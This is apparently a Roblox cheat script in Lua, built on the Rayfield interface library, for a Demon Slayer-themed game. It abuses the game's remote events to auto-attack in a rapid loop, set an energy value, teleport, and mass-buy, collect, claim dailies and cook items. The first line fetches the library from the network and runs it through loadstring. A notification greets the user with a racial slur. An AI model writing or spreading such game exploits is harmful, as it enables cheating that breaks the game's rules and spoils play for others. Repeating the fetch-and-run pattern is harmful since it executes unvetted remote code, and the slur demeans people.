local Rayfield = loadstring(game:HttpGet('https://sirius.menu/rayfield'))()

-- Define your custom theme table
local MyTheme = {
    -- General Text Color
    TextColor = Color3.fromRGB(240, 240, 240),

    -- Backgrounds
    Background = Color3.fromRGB(0, 0, 0), -- Pure black background
    Topbar = Color3.fromRGB(30, 30, 30),
    Shadow = Color3.fromRGB(10, 10, 10),

    NotificationBackground = Color3.fromRGB(15, 15, 15),
    NotificationActionsBackground = Color3.fromRGB(230, 230, 230),

    TabBackground = Color3.fromRGB(50, 50, 50),
    TabStroke = Color3.fromRGB(70, 70, 70),
    TabBackgroundSelected = Color3.fromRGB(255, 235, 59), -- Yellow highlight
    TabTextColor = Color3.fromRGB(240, 240, 240),
    SelectedTabTextColor = Color3.fromRGB(33, 33, 33),

    ElementBackground = Color3.fromRGB(20, 20, 20),
    ElementBackgroundHover = Color3.fromRGB(35, 35, 35),
    SecondaryElementBackground = Color3.fromRGB(10, 10, 10),
    ElementStroke = Color3.fromRGB(70, 70, 70),
    SecondaryElementStroke = Color3.fromRGB(45, 45, 45),

    -- Slider (yellow)
    SliderBackground = Color3.fromRGB(255, 214, 0),  -- Bright yellow
    SliderProgress = Color3.fromRGB(255, 235, 59),   -- Lighter yellow
    SliderStroke = Color3.fromRGB(255, 214, 0),

    -- Button (yellow)
    ButtonBackground = Color3.fromRGB(255, 214, 0),
    ButtonBackgroundHover = Color3.fromRGB(255, 235, 59),
    ButtonTextColor = Color3.fromRGB(33, 33, 33),

    -- Toggles
    ToggleBackground = Color3.fromRGB(25, 25, 25),
    ToggleEnabled = Color3.fromRGB(255, 235, 59),
    ToggleDisabled = Color3.fromRGB(100, 100, 100),
    ToggleEnabledStroke = Color3.fromRGB(255, 214, 0),
    ToggleDisabledStroke = Color3.fromRGB(125, 125, 125),
    ToggleEnabledOuterStroke = Color3.fromRGB(100, 100, 100),
    ToggleDisabledOuterStroke = Color3.fromRGB(65, 65, 65),

    DropdownSelected = Color3.fromRGB(40, 40, 40),
    DropdownUnselected = Color3.fromRGB(30, 30, 30),

    InputBackground = Color3.fromRGB(15, 15, 15),
    InputStroke = Color3.fromRGB(65, 65, 65),
    PlaceholderColor = Color3.fromRGB(178, 178, 178),

    -- Blur effect
    UseBlur = true,
    BlurIntensity = 15, -- Adjust for more/less blur
}

local Window = Rayfield:CreateWindow({
   Name = "Unknown Hub",
   Icon = "github", -- Icon in Topbar. Can use Lucide Icons (string) or Roblox Image (number). 0 to use no icon (default).
   LoadingTitle = "Unknown",
   LoadingSubtitle = "by Unknown",
   ShowText = "Unknown", -- for mobile users to unhide rayfield, change if you'd like
   Theme = "MyTheme", -- Check https://docs.sirius.menu/rayfield/configuration/themes

   ToggleUIKeybind = "K", -- The keybind to toggle the UI visibility (string like "K" or Enum.KeyCode)

   DisableRayfieldPrompts = false,
   DisableBuildWarnings = false, -- Prevents Rayfield from warning when the script has a version mismatch with the interface

   ConfigurationSaving = {
      Enabled = true,
      FolderName = nil, -- Create a custom folder for your hub/
      FileName = "Big Hub"
   },

   Discord = {
      Enabled = false, -- Prompt the user to join your Discord server if their executor supports it
      Invite = "noinvitelink", -- The Discord invite code, do not include discord.gg/. E.g. discord.gg/ ABCD would be ABCD
      RememberJoins = true -- Set this to false to make them join the discord every time they load it up
   },

   KeySystem = false, -- Set this to true to use our key system
   KeySettings = {
      Title = "Untitled",
      Subtitle = "Key System",
      Note = "No method of obtaining the key is provided", -- Use this to tell the user how to get a key
      FileName = "Key", -- It is recommended to use something unique as other scripts using Rayfield may overwrite your key file
      SaveKey = true, -- The user's key will be saved, but if you change the key, they will be unable to use your script
      GrabKeyFromSite = false, -- If this is true, set Key below to the RAW site you would like Rayfield to get the key from
      Key = {"Hello"} -- List of keys that will be accepted by the system, can be RAW file links (pastebin, github etc) or simple strings ("hello","key22")
   }
})

local MainTab = Window:CreateTab("Main ", "home") -- Title, Image
local MainSection = MainTab:CreateSection("💥 Enhancements💥")
Rayfield:Notify({
   Title = "Execution Done",
   Content = "Have fun scripting my nigga!",
   Duration = 1,
   Image = nil,
})

local Toggle = MainTab:CreateToggle({
    Name = "⚔️ Combat Boosts",
    CurrentValue = false,
    Flag = "AutoAttackToggle",
    Callback = function(Value)
        getgenv().autoAttack = Value
        print("Auto Attack:", getgenv().autoAttack)

        -- Notification setup
        if getgenv().autoAttack then
            Rayfield:Notify({
                Title = "⚔️ Combat Boosts",
                Content = "Auto Attack Enabled",
                Duration = 2,
                Image = nil,
            })

            -- Auto attack loop
            task.spawn(function()
                local attackInterval = 0.05
                local ReplicatedStorage = game:GetService("ReplicatedStorage")
                local remote = ReplicatedStorage:WaitForChild("RemoteEvents"):WaitForChild("GeneralAttack")

                while getgenv().autoAttack do
                    pcall(function()
                        remote:FireServer(1)
                    end)
                    task.wait(attackInterval)
                end
            end)
        else
            Rayfield:Notify({
                Title = "⚔️ Combat Boosts",
                Content = "Auto Attack Disabled",
                Duration = 2,
                Image = nil,
            })
        end
    end,
})



local Slider = MainTab:CreateSlider({
    Name = "⚡Energy Addition",
    Range = {0, 100},
    Increment = 1,
    Suffix = "%",
    CurrentValue = 50,
    Flag = "EnergySlider",
    Callback = function(Value)
        -- Get the player and update the value
        local player = game.Players.LocalPlayer
        if player and player:FindFirstChild("LeaderEnergy") then
            player.LeaderEnergy.Value = Value
        else
            warn("LeaderEnergy not found for player")
        end
    end,
})

local Teleport = Window:CreateTab(" Teleport", "footprints") -- Title, Image
local Section = Teleport:CreateSection("Areas")

-- 🗺️ TELEPORT TAB BUTTONS

-- Helper function for teleporting
local function TeleportTo(areaName)
    local args = { areaName }
    game:GetService("ReplicatedStorage"):WaitForChild("RemoteEvents"):WaitForChild("AreaTeleport"):FireServer(unpack(args))

    -- Notify player
    Rayfield:Notify({
        Title = "🗺️ Teleport",
        Content = "Teleported to " .. areaName,
        Duration = 2,
        Image = nil,
    })
end

-- Wisteria Peak
local Button1 = Teleport:CreateButton({
    Name = "🌸 Wisteria Peak",
    Callback = function()
        TeleportTo("Wisteria Peak")
    end,
})

-- Wisteria Village
local Button2 = Teleport:CreateButton({
    Name = "🏘️ Wisteria Village",
    Callback = function()
        TeleportTo("Wisteria Village")
    end,
})

-- Farmland
local Button3 = Teleport:CreateButton({
    Name = "🌾 Farmland",
    Callback = function()
        TeleportTo("Farmland")
    end,
})

-- Train Station
local Button4 = Teleport:CreateButton({
    Name = "🚂 Train Station",
    Callback = function()
        TeleportTo("Train Station")
    end,
})

-- Wilderness
local Button5 = Teleport:CreateButton({
    Name = "🌲 Wilderness",
    Callback = function()
        TeleportTo("Wilderness")
    end,
})

-- Ubuyashiki Residence
local Button6 = Teleport:CreateButton({
    Name = "🏯 Ubuyashiki Residence",
    Callback = function()
        TeleportTo("Ubuyashiki Residence")
    end,
})

-- Tamayo's Manor
local Button7 = Teleport:CreateButton({
    Name = "🏮 Tamayo's Manor",
    Callback = function()
        TeleportTo("Tamayo Manor")
    end,
})

-- Cave Pond
local Button8 = Teleport:CreateButton({
    Name = "🪷 Cave Pond",
    Callback = function()
        TeleportTo("Cave Pond")
    end,
})

local Automation = Window:CreateTab(" Automation", "calendar")
local Section = Automation:CreateSection("🛒 Automation")

local automationStates = {
    autoFood = false,
    autoCollect = false,
    autoIngredients = false,
    autoWorms = false,
}

local Button1 = Automation:CreateButton({
    Name = "🍽️ Auto Buy Daily Food",
    Callback = function()
        if automationStates.autoFood then
            Rayfield:Notify({
                Title = "🍽️ Auto Buy Daily Food",
                Content = "This action is already done.",
                Duration = 2,
                Image = nil,
            })
            return
        end

        automationStates.autoFood = true

        local remote = game:GetService("ReplicatedStorage"):WaitForChild("WuKong"):WaitForChild("RemoteActionFunction")
        local ids = {13, 14, 15, 16}

        for _, id in ipairs(ids) do
            local args = {
                string.format("/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\232\180\173\228\185\176/\232\180\173\228\185\176\233\163\159\231\137\169%d?\232\180\173\228\185\176", id)
            }
            remote:InvokeServer(unpack(args))
        end

        Rayfield:Notify({
            Title = "🍽️ Auto Buy Daily Food",
            Content = "Successfully bought all daily food!",
            Duration = 2,
            Image = nil,
        })
    end,
})

local Button2 = Automation:CreateButton({
    Name = "🌾 Auto Collect All Ingredients",
    Callback = function()
        if automationStates.autoCollect then
            Rayfield:Notify({
                Title = "🌾 Auto Collect All Ingredients",
                Content = "This action is already done.",
                Duration = 2,
                Image = nil,
            })
            return
        end

        automationStates.autoCollect = true

        task.spawn(function()
            local WuKong = game:GetService("ReplicatedStorage"):WaitForChild("WuKong")
            local Remote = WuKong:WaitForChild("RemoteActionFunction")

            local codes = {
                "204", "101", "205", "301", "302", "303", "501",
                "201", "202", "203", "105", "1001", "305", "109",
                "505", "504", "102", "103", "304", "1006",
                "1002", "106", "108", "401", "403", "404", "405", "110"
            }

            for _, code in ipairs(codes) do
                local args = {
                    string.format(
                        "/\233\163\159\231\137\169\231\179\187\231\187\159/" ..
                        "\233\163\159\230\157\144\231\179\187\231\187\159/" ..
                        "\233\163\159\230\157\144\233\135\135\233\155\134/" ..
                        "\233\135\135\233\155\134%s?\232\180\173\228\185\176", 
                        code
                    ),
                    "__null__",
                    "__null__",
                    "__null__"
                }

                Remote:InvokeServer(unpack(args))
                task.wait(0.1)
            end

            Rayfield:Notify({
                Title = "🌾 Auto Collect All Ingredients",
                Content = "Successfully collected all ingredients!",
                Duration = 2,
                Image = nil,
            })
        end)
    end,
})

local Button3 = Automation:CreateButton({
    Name = "🍽️ Auto Buy Ingredients",
    Callback = function()
        if automationStates.autoIngredients then
            Rayfield:Notify({
                Title = "🍽️ Auto Buy Ingredients",
                Content = "This action is already done.",
                Duration = 2,
                Image = nil,
            })
            return
        end

        automationStates.autoIngredients = true

        task.spawn(function()
            local WuKong = game:GetService("ReplicatedStorage"):WaitForChild("WuKong")
            local Remote = WuKong:WaitForChild("RemoteActionFunction")

            local shopItems = {
                { code = "2001", limit = 200 },
                { code = "2002", limit = 200 },
                { code = "2004", limit = 200 },
                { code = "3001", limit = 200 },
                { code = "3002", limit = 200 }
            }

            for _, item in ipairs(shopItems) do
                for i = 1, item.limit do
                    local args = {
                        string.format(
                            "/\233\163\159\231\137\169\231\179\187\231\187\159/" ..
                            "\233\163\159\230\157\144\231\179\187\231\187\159/" ..
                            "\233\163\159\230\157\144\232\180\173\228\185\176/" ..
                            "\232\180\173\228\185\176\233\163\159\230\157\144%s?\232\180\173\228\185\176",
                            item.code
                        )
                    }

                    Remote:InvokeServer(unpack(args))
                    task.wait(0.1)
                end
            end

            Rayfield:Notify({
                Title = "🍽️ Auto Buy Ingredients",
                Content = "Successfully bought 200 of each ingredient!",
                Duration = 2,
                Image = nil,
            })
        end)
    end,
})

local Button4 = Automation:CreateButton({
    Name = "🐌 Auto Buy Worms",
    Callback = function()
        if automationStates.autoWorms then
            Rayfield:Notify({
                Title = "🪱 Auto Buy Worms",
                Content = "You’ve already purchased all worms today.",
                Duration = 2,
                Image = nil,
            })
            return
        end

        automationStates.autoWorms = true

        task.spawn(function()
            local WuKong = game:GetService("ReplicatedStorage"):WaitForChild("WuKong")
            local Remote = WuKong:WaitForChild("RemoteActionFunction")

            local shopItems = {
                "1_1",
                "1_2",
                "1_3",
                "1_4",
                "1_5",
                "1_6"
            }

            for _, code in ipairs(shopItems) do
                local args = {
                    string.format(
                        "/\233\146\147\233\177\188\231\179\187\231\187\159/" ..
                        "\233\177\188\233\165\181\229\149\134\228\186\186/" ..
                        "\232\180\173\228\185\176\233\177\188\233\165\181%s?\232\180\173\228\185\176",
                        code
                    )
                }

                Remote:InvokeServer(unpack(args))
                task.wait(0.1)
            end

            Rayfield:Notify({
                Title = "🪱 Auto Buy Worms",
                Content = "Successfully bought all worms!",
                Duration = 2,
                Image = nil,
            })
        end)
    end,
})

local ButtonAutoCollectRewards = Automation:CreateButton({
    Name = "🎁 Auto Collect Rewards",
    Callback = function()
        if automationStates.autoCollectRewards then
            Rayfield:Notify({
                Title = "🎁 Auto Collect Rewards",
                Content = "This action is already done.",
                Duration = 2,
                Image = nil,
            })
            return
        end

        automationStates.autoCollectRewards = true

        local args = {
            "/\229\184\184\233\169\187\230\175\143\230\151\165\231\153\187\229\189\149\229\165\150\229\138\177/\233\162\134\229\143\150\229\184\184\233\169\187\230\175\143\230\151\165\231\153\187\229\189\149\229\165\150\229\138\177?\232\180\173\228\185\176",
            "__null__",
            "__null__"
        }

        game:GetService("ReplicatedStorage"):WaitForChild("WuKong"):WaitForChild("RemoteActionFunction"):InvokeServer(unpack(args))

        Rayfield:Notify({
            Title = "🎁 Auto Collect Rewards",
            Content = "The action has been sent to the server.",
            Duration = 2,
            Image = nil,
        })
    end
})


local Dailys = Window:CreateTab(" Dailys ", "calendar-check")
local Section = Dailys:CreateSection("Claim your daily rewards")

local claimedCount = 0
local MAX_CLAIMS = 3
local busy = false

local Button = Dailys:CreateButton({
	Name = "🎁Claim Daily Rewards",
	Callback = function()
		if busy then return end
		if claimedCount >= MAX_CLAIMS then
			Rayfield:Notify({
				Title = "Already Claimed!",
				Content = "You have collected your dailys the maximum number of times.",
				Duration = 2,
				Image = 4483362458,
			})
			return
		end

		busy = true

		local ReplicatedStorage = game:GetService("ReplicatedStorage")
		local WuKong = ReplicatedStorage:FindFirstChild("WuKong")
		if not WuKong then
			Rayfield:Notify({
				Title = "Error",
				Content = "WuKong folder not found in ReplicatedStorage.",
				Duration = 2,
				Image = 4483362458,
			})
			busy = false
			return
		end

		local Remote = WuKong:FindFirstChild("RemoteActionFunction")
		if not Remote then
			Rayfield:Notify({
				Title = "Error",
				Content = "RemoteActionFunction not found.",
				Duration = 2,
				Image = 4483362458,
			})
			busy = false
			return
		end

		-- ✅ Actual daily claim argument codes (kept as you provided)
		local dailyArgs = {
			{"/\228\187\187\229\138\161/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\132/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\1325/\230\175\143\230\151\165\228\187\187\229\138\161\231\187\1325_\233\154\143\230\156\186\228\187\187\229\138\1611?\232\180\173\228\185\176"}, -- 5 min online
			{"/\228\187\187\229\138\161/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\132/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\1323/\230\175\143\230\151\165\228\187\187\229\138\161\231\187\1323_\233\154\143\230\156\186\228\187\187\229\138\1611?\232\180\173\228\185\176"}, -- Complete 1 cabin (Infinite Train)
			{"/\228\187\187\229\138\161/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\132/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\1322/\230\175\143\230\151\165\228\187\187\229\138\161\231\187\1322_\233\154\143\230\156\186\228\187\187\229\138\1611?\232\180\173\228\185\176"}, -- Complete 1 boss fight
			{"/\228\187\187\229\138\161/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\132/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\1324/\230\175\143\230\151\165\228\187\187\229\138\161\231\187\1324_\233\154\143\230\156\186\228\187\187\229\138\1611?\232\180\173\228\185\176"}, -- Complete 1 raid
			{"/\228\187\187\229\138\161/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\132/\230\151\165\229\184\184\228\187\187\229\138\161\229\136\134\231\187\1321/\230\175\143\230\151\165\228\187\187\229\138\161\231\187\1321_\233\154\143\230\156\186\228\187\187\229\138\1611?\232\180\173\228\185\176"}, -- Complete 4 daily missions
		}

		-- Claim all daily rewards (wrapped in pcall)
		for _, args in ipairs(dailyArgs) do
			local ok, err = pcall(function()
				Remote:InvokeServer(unpack(args))
			end)
			if not ok then
				-- optionally log or notify a single failure, but keep attempting remaining args
				warn("Daily claim call failed:", err)
			end
			task.wait(0.1)
		end

		claimedCount = claimedCount + 1
		busy = false

		if claimedCount >= MAX_CLAIMS then
			Rayfield:Notify({
				Title = "Dailys Claimed!",
				Content = "You successfully collected today's dailys!",
				Duration = 6,
				Image = 4483362458,
			})
		else
			Rayfield:Notify({
				Title = "Dailys Claimed!",
				Content = ("Claimed %d / %d times."):format(claimedCount, MAX_CLAIMS),
				Duration = 2,
				Image = 4483362458,
			})
		end
	end,
})


local Train = Window:CreateTab(" Train", "train-front") -- Title, Image

Train:CreateSection("Enter Train")

local ButtonEnterLeaveTrain = Train:CreateButton({
    Name = "🚉 Enter / Leave Train",
    Callback = function()
        -- Toggle train state
        getgenv().inTrain = not getgenv().inTrain

        local ReplicatedStorage = game:GetService("ReplicatedStorage")
        local remote = ReplicatedStorage:WaitForChild("RemoteEvents"):WaitForChild("EnterTrain")

        if getgenv().inTrain then
            -- Enter train
            local args = {
                true,
                CFrame.new(
                    -1009.036376953125,
                    147.53997802734375,
                    -173.60595703125,
                    -1.0000001192092896,
                    0,
                    -8.742790669202805e-08,
                    0,
                    1,
                    0,
                    8.742790669202805e-08,
                    0,
                    -1.0000001192092896
                )
            }
            remote:FireServer(unpack(args))

            Rayfield:Notify({
                Title = "🚆 Train System",
                Content = "You have entered the train!",
                Duration = 2,
                Image = 4483362458,
            })
        else
            -- Leave train
            local args = { false }
            remote:FireServer(unpack(args))

            Rayfield:Notify({
                Title = "🚆 Train System",
                Content = "You have left the train!",
                Duration = 2,
                Image = 4483362458,
            })
        end
    end,
})

Train:CreateSection("🍱 Train Food")

local ButtonTrainFood = Train:CreateButton({
    Name = "🍱 Train Food",
    Callback = function()
        -- Train Food Scripts
        local args1 = {
            "/\233\163\159\231\137\169\231\179\187\231\187\159/\228\189\191\231\148\168\233\163\159\231\137\169/\228\189\191\231\148\168\233\163\159\231\137\16918?\232\180\173\228\185\176"
        }
        game:GetService("ReplicatedStorage"):WaitForChild("WuKong"):WaitForChild("RemoteActionFunction"):InvokeServer(unpack(args1))

        local args2 = {
            "/\233\163\159\231\137\169\231\179\187\231\187\159/\228\189\191\231\148\168\233\163\159\231\137\169/\228\189\191\231\148\168\233\163\159\231\137\16925?\232\180\173\228\185\176"
        }
        game:GetService("ReplicatedStorage"):WaitForChild("WuKong"):WaitForChild("RemoteActionFunction"):InvokeServer(unpack(args2))

        local args3 = {
            "/\233\163\159\231\137\169\231\179\187\231\187\159/\228\189\191\231\148\168\233\163\159\231\137\169/\228\189\191\231\148\168\233\163\159\231\137\16917?\232\180\173\228\185\176"
        }
        game:GetService("ReplicatedStorage"):WaitForChild("WuKong"):WaitForChild("RemoteActionFunction"):InvokeServer(unpack(args3))

        -- Notify
        Rayfield:Notify({
            Title = "🍱 Train Food",
            Content = "Food training complete!",
            Duration = 2,
            Image = 4483362458,
        })
    end,
})


Train:CreateSection("⚙️ Train Loadout")

local ButtonTrainLoadout = Train:CreateButton({
    Name = "⚙️ Train Loadout",
    Callback = function()
        -- Equip Pet
        local args1 = {
            true,
            16,
            3
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("RemoteEvents")
            :WaitForChild("EquipPet")
            :FireServer(unpack(args1))

        -- Equip Accessories
        local args2 = {
            "EquipAccessory",
            "\228\184\141\230\173\187\229\183\157\229\174\158\229\188\165",
            "1",
            "s278"
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("Packages")
            :WaitForChild("EventBus")
            :WaitForChild("EventProvider")
            :WaitForChild("default_RemoteEvent")
            :FireServer(unpack(args2))

        local args3 = {
            "EquipAccessory",
            "\228\184\141\230\173\187\229\183\157\229\174\158\229\188\165",
            "3",
            "s323"
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("Packages")
            :WaitForChild("EventBus")
            :WaitForChild("EventProvider")
            :WaitForChild("default_RemoteEvent")
            :FireServer(unpack(args3))

        local args4 = {
            "EquipAccessory",
            "\228\184\141\230\173\187\229\183\157\229\174\158\229\188\165",
            "4",
            "s20"
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("Packages")
            :WaitForChild("EventBus")
            :WaitForChild("EventProvider")
            :WaitForChild("default_RemoteEvent")
            :FireServer(unpack(args4))

        -- Notify
        Rayfield:Notify({
            Title = "⚙️ Train Loadout",
            Content = "Loadout equipped successfully!",
            Duration = 2,
            Image = 4483362458,
        })
    end,
})


Train:CreateSection("👑 Boss Build")

local ButtonBossBuild = Train:CreateButton({
    Name = "👑 Boss Build",
    Callback = function()
        -- 🐾 Equip Pet
        local petArgs = {
            true,
            17,
            3
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("RemoteEvents")
            :WaitForChild("EquipPet")
            :FireServer(unpack(petArgs))

        -- 🧢 Equip First Accessory
        local args1 = {
            "EquipAccessory",
            "\228\184\141\230\173\187\229\183\157\229\174\158\229\188\165",
            "1",
            "s17"
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("Packages")
            :WaitForChild("EventBus")
            :WaitForChild("EventProvider")
            :WaitForChild("default_RemoteEvent")
            :FireServer(unpack(args1))

        -- 🧤 Equip Second Accessory
        local args2 = {
            "EquipAccessory",
            "\228\184\141\230\173\187\229\183\157\229\174\158\229\188\165",
            "3",
            "s253"
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("Packages")
            :WaitForChild("EventBus")
            :WaitForChild("EventProvider")
            :WaitForChild("default_RemoteEvent")
            :FireServer(unpack(args2))

        -- 🦾 Equip Third Accessory
        local args3 = {
            "EquipAccessory",
            "\228\184\141\230\173\187\229\183\157\229\174\158\229\188\165",
            "4",
            "s806"
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("Packages")
            :WaitForChild("EventBus")
            :WaitForChild("EventProvider")
            :WaitForChild("default_RemoteEvent")
            :FireServer(unpack(args3))

        -- 🔔 Notify Player
        Rayfield:Notify({
            Title = "👑 Boss Build",
            Content = "Boss build equipped successfully!",
            Duration = 2,
            Image = 4483362458,
        })
    end,
})




Train:CreateSection("🍱 Boss Build Food")

local ButtonBossBuildFood = Train:CreateButton({
    Name = "🍱 Boss Build Food",
    Callback = function()
        -- Run the 25? code once
        local args4 = {
            "/\233\163\159\231\137\169\231\179\187\231\187\159/\228\189\191\231\148\168\233\163\159\231\137\169/\228\189\191\231\148\168\233\163\159\231\137\16925?\232\180\173\228\185\176"
        }
        game:GetService("ReplicatedStorage")
            :WaitForChild("WuKong")
            :WaitForChild("RemoteActionFunction")
            :InvokeServer(unpack(args4))

        -- Run the 7? code 5 times
        local args5 = {
            "/\233\163\159\231\137\169\231\179\187\231\187\159/\228\189\191\231\148\168\233\163\159\231\137\169/\228\189\191\231\148\168\233\163\159\231\137\1697?\232\180\173\228\185\176"
        }
        for i = 1, 5 do
            game:GetService("ReplicatedStorage")
                :WaitForChild("WuKong")
                :WaitForChild("RemoteActionFunction")
                :InvokeServer(unpack(args5))
        end

        -- Run the 1? code 10 times
        local args6 = {
            "/\233\163\159\231\137\169\231\179\187\231\187\159/\228\189\191\231\148\168\233\163\159\231\137\169/\228\189\191\231\148\168\233\163\159\231\137\1691?\232\180\173\228\185\176"
        }
        for i = 1, 10 do
            game:GetService("ReplicatedStorage")
                :WaitForChild("WuKong")
                :WaitForChild("RemoteActionFunction")
                :InvokeServer(unpack(args6))
        end

        Rayfield:Notify({
            Title = "🍱 Boss Build Food",
            Content = "Boss build food used!",
            Duration = 2,
            Image = 4483362458,
        })
    end,
})

local AutoCook = Window:CreateTab(" Auto Cook ", "cooking-pot")
local Section = AutoCook:CreateSection("Cook Food by Your Choice")

local function colorize(text, hex)
    return "<font color='"..hex.."'>"..text.."</font>"
end

local foods = {
    {name="Roasted River Fish", hex="#808080", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1445?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Roasted Mandarin Fish", hex="#808080", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1443?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Roast Carp", hex="#808080", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1444?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Roasted Grass Carp", hex="#808080", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1441?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Roasted Basa Fish", hex="#808080", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1442?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Jam", hex="#808080", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14423?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Roasted Snakehead", hex="#808080", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1446?\229\164\154\230\172\161\232\180\173\228\185\176"},

    {name="Carp Soup", hex="#3b82f6", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14410?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Green Salad", hex="#3b82f6", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14424?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Black Fish Soup", hex="#3b82f6", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14412?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Fugu Soup", hex="#3b82f6", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14411?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Katsuobu Soup", hex="#3b82f6", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1447?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Mandarin Fish Soup", hex="#3b82f6", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1449?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Basa Fish Soup", hex="#3b82f6", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\1448?\229\164\154\230\172\161\232\180\173\228\185\176"},

    {name="Steamed Snapper", hex="#a855f7", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14416?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Steamed Flounder", hex="#a855f7", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14413?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Steamed Tilapia", hex="#a855f7", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14415?\229\164\154\230\172\161\232\180\173\228\185\176"},

    {name="Fried Rice", hex="#facc15", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14425?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Pumpkin Pie", hex="#facc15", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14426?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Unagi Sushi", hex="#facc15", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14419?\229\164\154\230\172\161\232\180\173\228\185\176"},
    {name="Cod Sushi", hex="#facc15", code="/\233\163\159\231\137\169\231\179\187\231\187\159/\233\163\159\231\137\169\229\144\136\230\136\144/\233\163\159\231\137\169\229\144\136\230\136\14417?\229\164\154\230\172\161\232\180\173\228\185\176"}
}

local quantities = {}
for _, food in ipairs(foods) do
    quantities[food.name] = 1
    AutoCook:CreateInput({
        Name = colorize(food.name .. " Quantity", food.hex),
        PlaceholderText = "Enter quantity",
        RemoveTextAfterFocusLost = false,
        RichText = true,
        Callback = function(value)
            local num = tonumber(value)
            if num and num > 0 then
                quantities[food.name] = num
                Rayfield:Notify({Title = "Quantity Set", Content = "Will cook "..num.."x "..food.name, Duration = 2.5})
            else
                Rayfield:Notify({Title = "Invalid", Content = "Enter a positive number.", Duration = 2.5})
            end
        end
    })
    AutoCook:CreateButton({
        Name = colorize("Cook "..food.name, food.hex),
        Callback = function()
            local qty = quantities[food.name] or 1
            for i = 1, qty do
                pcall(function()
                    local args = {food.code, 1}
                    game:GetService("ReplicatedStorage"):WaitForChild("WuKong"):WaitForChild("RemoteActionFunction"):InvokeServer(unpack(args))
                end)
            end
            Rayfield:Notify({Title = "Cooked "..food.name, Content = "Cooked x"..qty, Duration = 3, Image = 4483362458})
        end,
        RichText = true
    })
